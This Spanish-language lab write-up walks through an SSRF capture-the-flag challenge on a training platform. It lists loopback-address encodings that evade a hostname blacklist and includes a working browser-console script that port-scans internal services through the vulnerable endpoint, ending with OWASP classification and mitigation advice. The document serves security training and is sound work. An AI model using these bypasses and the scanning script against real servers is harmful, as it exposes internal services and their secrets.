# Lab: Cotizaciones Dólar

**Plataforma:** Software Seguro (softwareseguro.com.ar)
**Categoría:** SSRF (Server-Side Request Forgery)
**Objetivo del lab:** Llegar a un servicio interno expuesto en la ruta `/config/security`, supuestamente accesible "solo desde localhost" y escuchando en un puerto desconocido entre el 4000 y el 6000.

---

## 1. Reconocimiento

La app muestra cotizaciones del dólar de dos "fuentes". Inspeccionando la pestaña **Red** del navegador mientras la página actualiza, aparece:

```
POST /check-stock
Body: {"url": "https://dolarapi.com/v1/dolares/oficial"}   (Fuente A)
Body: {"url": "https://criptoya.com/api/dolar"}            (Fuente B)
```

El backend recibe una **URL arbitraria** del cliente y la consulta él mismo del lado del servidor — sin validar que sea una de las fuentes "confiables" esperadas. Ese es el **punto de inyección SSRF**: el servidor hace de proxy hacia cualquier URL que se le mande.

## 2. Primer intento y descubrimiento del filtro (blacklist)

Se probó mandar directamente:

```json
{"url": "http://localhost:4000/config/security"}
```

Respuesta:

```json
{"error": "Error: El dominio localhost no está permitido"}
```

Barriendo los 2001 puertos del rango (4000-6000) con ese mismo payload, **todos** devolvieron exactamente el mismo error (`400`, mismo mensaje) — confirmando que hay una **blacklist por nombre de host** que bloquea el string `"localhost"` antes de siquiera intentar conectar a ningún puerto.

## 3. Bypass del filtro

Se probaron formas alternativas de referirse a la misma IP de loopback (127.0.0.1), para ver cuáles reconoce la blacklist y cuáles no:

| Host probado | Resultado |
|---|---|
| `localhost` / `LOCALHOST` | **Bloqueado** — "El dominio localhost no está permitido" |
| `127.0.0.1` | **Bloqueado** — "No se permiten direcciones IP directas" |
| `0.0.0.0` | **Bloqueado** — "No se permiten direcciones IP directas" |
| `127.1` (forma abreviada) | **Pasa** el filtro (503 "no se pudo conectar", el error normal de puerto cerrado) |
| `[::1]` (loopback IPv6) | **Pasa** el filtro |
| `0x7f000001` (hex) | **Pasa** el filtro |
| `2130706433` (decimal) | **Pasa** el filtro |
| `017700000001` (octal) | **Pasa** el filtro |
| `localhost.` / `127.0.0.1.` (con punto final) | **Pasa** el filtro |

**Causa raíz:** la blacklist solo reconoce las formas "obvias" de nombrar el host local (`localhost`, `127.0.0.1`, `0.0.0.0`), pero no contempla que **existen múltiples representaciones equivalentes de la misma IP** (abreviada, hexadecimal, decimal, octal, IPv6, con punto final). Todas esas variantes resuelven exactamente al mismo host, pero el filtro de string no las reconoce. Este es un patrón clásico de bypass de SSRF: **las listas negras basadas en texto son evadibles**, porque el espacio de representaciones de una IP es mucho más grande de lo que el filtro contempla.

## 4. Explotación: barrido de puertos con el bypass

Usando `127.1` (una de las variantes que pasa el filtro), se recorrió el rango completo 4000-6000 contra `/check-stock`, con un script en la consola del navegador (mismo origen que la API → sin problema de CORS):

```javascript
(async () => {
  async function probe(p){
    const r = await fetch("/check-stock", {
      method:"POST",
      headers:{"Content-Type":"application/json"},
      body: JSON.stringify({url:`http://127.1:${p}/config/security`})
    });
    const t = await r.text();
    return {code:r.status, body:t};
  }
  const all = [];
  const B = 50;
  for(let s=4000; s<=6000; s+=B){
    const ports=[]; for(let p=s; p<Math.min(s+B,6001); p++) ports.push(p);
    const rs = await Promise.all(ports.map(p => probe(p).then(r=>({p,...r}))));
    rs.forEach(x=>all.push(x));
  }
  // La mayoría de los puertos (cerrados) comparten la misma "firma" de
  // código + tamaño de respuesta. Los que difieren son los interesantes.
  const tally={}; all.forEach(x=>{const k=x.code+":"+x.body.length; tally[k]=(tally[k]||0)+1;});
  let common=null,max=0; for(const k in tally) if(tally[k]>max){max=tally[k];common=k;}
  const hits=all.filter(x=>(x.code+":"+x.body.length)!==common);
  console.log("Firma comun (cerrado):", common, "| puertos:", max);
  console.log("HALLAZGOS:", hits.length);
  hits.forEach(h=>console.log("PUERTO", h.p, "->", h.code, h.body.slice(0,800)));
})();
```

**Lógica del script:** en vez de leer cada una de las 2001 respuestas a mano, se agrupan por su "firma" (código HTTP + largo del body). Los puertos cerrados comparten todos la misma firma (`503`, mismo tamaño); los que tengan una firma distinta son los que vale la pena mirar.

## 5. Resultado
![Evidencia — Laboratorio Cotizaciones Dolar](Cotizaciones.png)
De 2001 puertos, **2 dieron una firma distinta** a la de "puerto cerrado":

```
PUERTO 5000 -> 200  (Flask/Werkzeug, pero 404 Not Found — hay un servicio ahí, pero no en esa ruta)
PUERTO 5001 -> 200  {
  "allowed_origins": ["http://localhost:5000"],
  "api_key": "bff48bf153224fbfdb8f6cc898cd7bb1",
  "enable_2fa": false,
  "encryption_method": "AES-256",
  "jwt_algorithm": "HS256",
  "password_min_length": 8,
  "session_timeout": 3600
}
```

El puerto **5001** es el servicio interno "tan seguro" del enunciado: expone su configuración completa, incluida la **API key** de la aplicación.

**Flag:** `bff48bf153224fbfdb8f6cc898cd7bb1`

## 6. Clasificación OWASP

| Vulnerabilidad | Categoría OWASP |
|---|---|
| SSRF: el servidor consulta una URL arbitraria provista por el cliente | A10:2021 — Server-Side Request Forgery |
| Blacklist de host evadible mediante representaciones alternativas de la misma IP | A05 — Security Misconfiguration (control de acceso mal implementado) |
| Servicio interno sin autenticación, confiando únicamente en "ser inalcanzable desde afuera" | A01 — Broken Access Control / Insecure Design |

## 7. Lecciones / notas para el reporte final

- **"Solo accesible desde localhost" no es una medida de seguridad por sí sola si existe un SSRF.** El servidor vulnerable ES localhost para el servicio interno — por eso, controlarlo a él equivale a tener acceso directo al servicio "protegido".
- **Las blacklists de hostnames/IPs para prevenir SSRF casi siempre son evadibles.** Hay demasiadas formas de representar la misma IP (decimal, hex, octal, abreviada, con puntos extra, IPv6, DNS rebinding, redirecciones 302, etc.). La mitigación correcta es una **whitelist de destinos permitidos** (ideal: solo los dominios de las fuentes de cotización reales), resolviendo el hostname y validando la IP resultante contra rangos privados/loopback — nunca un filtro de texto sobre la URL cruda.
- **Servicios internos sin autenticación son de alto riesgo** aunque "nadie de afuera pueda llegar": basta un SSRF en cualquier otro componente de la red interna para exponerlos por completo, como pasó acá.
- **Metodología:** cuando una blacklist bloquea un payload, no asumir que el ataque es imposible — probar variantes semánticamente equivalentes del mismo valor (en este caso, todas las representaciones de `127.0.0.1`) suele encontrar el hueco.
